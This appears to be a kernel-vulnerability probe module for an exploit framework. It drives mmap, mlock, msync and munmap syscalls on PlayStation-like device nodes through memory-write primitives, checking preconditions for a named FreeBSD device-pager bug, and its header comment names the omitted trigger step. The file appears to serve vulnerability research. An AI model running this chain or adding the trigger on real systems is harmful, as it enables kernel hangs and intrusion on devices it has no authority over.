// probe220 — SAFE half of the device-pager test (no re-fault after invalidate).
//
// Preconditions for CVE-2026-49418 (FreeBSD-SA-26:37.vm):
//   * a device-pager mapping exists (d_mmap on a cdev)
//   * msync(MS_SYNC) and msync(MS_INVALIDATE) are reachable from the jail
//   * mlock/munlock are reachable
// It deliberately does NOT do the second mlock after MS_INVALIDATE, which is
// the step that double-inserts the page into devp_pglist (and, on this kernel
// generation, makes dev_pager_dealloc spin forever).  Single insert + munmap
// is the normal, safe path every device mapping uses.
//
//   r0: open /dev/hmd2_cmd, /dev/hmd_dist, /dev/camera (O_RDONLY)
//   r1: mmap(0, 0x4000, PROT_READ, MAP_SHARED, fd, 0)
//   r2: read 0x40 bytes at each VA; mlock + munlock each (page already resident)
//   r3: msync(MS_SYNC)
//   r4: msync(MS_INVALIDATE)
//   r5: munmap
const p220_SYS_OPEN = 5;
const p220_SYS_MUNMAP = 73;
const p220_SYS_MSYNC = 65;
const p220_SYS_MLOCK = 203;
const p220_SYS_MUNLOCK = 204;
const p220_SYS_MMAP = 477;

const p220_O_RDONLY = 0;
const p220_PROT_READ = 1;
const p220_MAP_SHARED = 1;
const p220_MS_INVALIDATE = 2;
const p220_MS_SYNC = 4;
const p220_PAGE = 0x4000;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

const p220_NAMES = ['/dev/hmd2_cmd', '/dev/hmd_dist', '/dev/camera'];
const p220_FDS = [];
const p220_MAPS = [];
const p220_READS = [];
const p220_MLOCK = [];

let p220_paths = [];

function p220_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p220_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function p220_hex(value) {
  if (value === null) return 'null';
  if (value < 0) return String(value);
  return '0x' + value.toString(16);
}

function p220_dump(addr, n) {
  try {
    return hex_bytes(read_memory(addr, n, 'P220_DUMP'));
  } catch (e) {
    return 'read=err';
  }
}

function poc_prepare() {
  for (const name of p220_NAMES) p220_paths.push(p220_str(name));
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return p220_paths.map((p, i) => ({
      rax: p220_SYS_OPEN,
      address: T.syscall_wrapper,
      args: [p, p220_O_RDONLY],
      tag: 'open' + i,
    }));
  }

  if (round === 1) {
    for (let i = 0; i < 3; i++) p220_FDS[i] = p220_prev(i + 1);
    return p220_FDS.map((fd, i) => ({
      rax: p220_SYS_MMAP,
      address: T.syscall_wrapper,
      args: [0, p220_PAGE, p220_PROT_READ, p220_MAP_SHARED, fd === null || fd < 0 ? -1 : fd, 0],
      tag: 'mmap' + i,
    }));
  }

  if (round === 2) {
    for (let i = 0; i < 3; i++) p220_MAPS[i] = p220_prev(i + 1);
    const plan = [];
    for (let i = 0; i < 3; i++) {
      const a = p220_MAPS[i];
      if (a !== null && a > 0x1000) {
        p220_READS[i] = p220_dump(a, 0x40);
        plan.push({ rax: p220_SYS_MLOCK, address: T.syscall_wrapper, args: [a, p220_PAGE], tag: 'mlock' + i });
        plan.push({ rax: p220_SYS_MUNLOCK, address: T.syscall_wrapper, args: [a, p220_PAGE], tag: 'munlock' + i });
      } else {
        p220_READS[i] = 'n/a';
      }
    }
    beacon(
      'P220_MAP',
      p220_NAMES.map((n, i) => `${n.replace('/dev/', '')}:fd=${p220_FDS[i]}:va=${p220_hex(p220_MAPS[i])}:${p220_READS[i]}`).join('|'),
    );
    return plan;
  }

  if (round === 3) {
    const plan = [];
    for (let i = 0; i < 3; i++) {
      const a = p220_MAPS[i];
      plan.push({
        rax: p220_SYS_MSYNC,
        address: T.syscall_wrapper,
        args: [a === null || a < 0 ? 0 : a, p220_PAGE, p220_MS_SYNC],
        tag: 'sync' + i,
      });
    }
    return plan;
  }

  if (round === 4) {
    const sync = [p220_prev(1), p220_prev(2), p220_prev(3)];
    beacon('P220_SYNC', sync.map((v) => (v === null ? 'null' : v)).join(','));
    const plan = [];
    for (let i = 0; i < 3; i++) {
      const a = p220_MAPS[i];
      plan.push({
        rax: p220_SYS_MSYNC,
        address: T.syscall_wrapper,
        args: [a === null || a < 0 ? 0 : a, p220_PAGE, p220_MS_INVALIDATE],
        tag: 'inval' + i,
      });
    }
    return plan;
  }

  const inval = [p220_prev(1), p220_prev(2), p220_prev(3)];
  beacon('P220_INVAL', inval.map((v) => (v === null ? 'null' : v)).join(','));
  return p220_MAPS.map((a, i) => ({
    rax: p220_SYS_MUNMAP,
    address: T.syscall_wrapper,
    args: [a === null || a < 0 ? 0 : a, p220_PAGE],
    tag: 'unmap' + i,
  }));
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  const unmap = [p220_prev(1), p220_prev(2), p220_prev(3)];
  beacon('P220', `unmap=${unmap.map((v) => (v === null ? 'null' : v)).join(',')}`);
}
